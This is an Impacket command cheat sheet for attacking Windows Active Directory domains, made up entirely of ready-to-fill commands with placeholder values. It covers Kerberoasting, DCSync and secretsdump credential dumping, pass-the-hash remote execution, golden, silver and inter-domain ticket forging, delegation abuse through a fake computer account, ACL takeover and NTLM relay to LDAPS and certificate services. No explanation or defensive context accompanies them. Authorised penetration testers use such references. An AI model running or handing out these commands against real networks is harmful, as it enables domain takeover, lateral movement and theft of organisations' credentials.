# Impacket Cheatsheet

```bash
# === Roasting & User Enum ===
impacket-GetUserSPNs <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP> -request -outputfile kerberoast.txt
impacket-GetNPUsers <DOMAIN>/ -usersfile valid_users.txt -dc-ip <DC_IP> -format hashcat -outputfile asrep.txt
impacket-GetNPUsers <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP> -request -outputfile asrep.txt
impacket-lookupsid <DOMAIN>/<USER>:'<PASSWORD>'@<DC_IP>

# === Secrets Dump / DCSync ===
impacket-secretsdump <DOMAIN>/<USER>:'<PASSWORD>'@<DC_IP> -just-dc-ntlm
impacket-secretsdump <DOMAIN>/<USER>@<DC_IP> -hashes :<NTLM_HASH> -just-dc-user krbtgt
impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL

# === Remote Execution ===
impacket-psexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
impacket-wmiexec <DOMAIN>/<USER>@<TARGET> -hashes :<NTLM_HASH>
impacket-smbexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
impacket-atexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET> "whoami"
impacket-dcomexec -object MMC20 <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
impacket-mssqlclient <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET> -windows-auth

# === Kerberos Tickets & OPtH ===
impacket-getTGT <DOMAIN>/<USER> -aesKey <AES256_KEY> -dc-ip <DC_IP>
impacket-ticketConverter ticket.kirbi ticket.ccache
impacket-ticketer -aesKey <KRBTGT_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> Administrator
impacket-ticketer -spn cifs/<TARGET> -aesKey <SERVICE_AES256> -domain-sid <DOMAIN_SID> -domain <DOMAIN> Administrator
impacket-ticketer -aesKey <CHILD_KRBTGT_AES256> -domain-sid <CHILD_SID> -domain <CHILD_DOMAIN> -extra-sid <ENTERPRISE_ADMIN_SID> Administrator
impacket-raiseChild -target-exec <PARENT_DC> <CHILD_DOMAIN>/Administrator:'<PASSWORD>'

# === Delegation & Computer Accounts ===
impacket-findDelegation <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP>
impacket-addcomputer -computer-name 'FakePC$' -computer-pass 'P@ss123!' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASSWORD>'
impacket-rbcd <DOMAIN>/<USER>:'<PASSWORD>' -delegate-to '<TARGET>$' -delegate-from 'FakePC$' -dc-ip <DC_IP> -action write
impacket-getST -spn cifs/<TARGET> -impersonate Administrator -dc-ip <DC_IP> <DOMAIN>/'FakePC$':'P@ss123!'

# === ACL Editing ===
impacket-owneredit -action write -new-owner '<USER>' -target '<TARGET_OBJECT>' -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'
impacket-dacledit -action write -rights FullControl -principal '<USER>' -target '<TARGET_OBJECT>' -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'

# === NTLM Relay ===
impacket-ntlmrelayx -tf relay_targets.txt -smb2support
impacket-ntlmrelayx -t ldaps://<DC_IP> --delegate-access
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

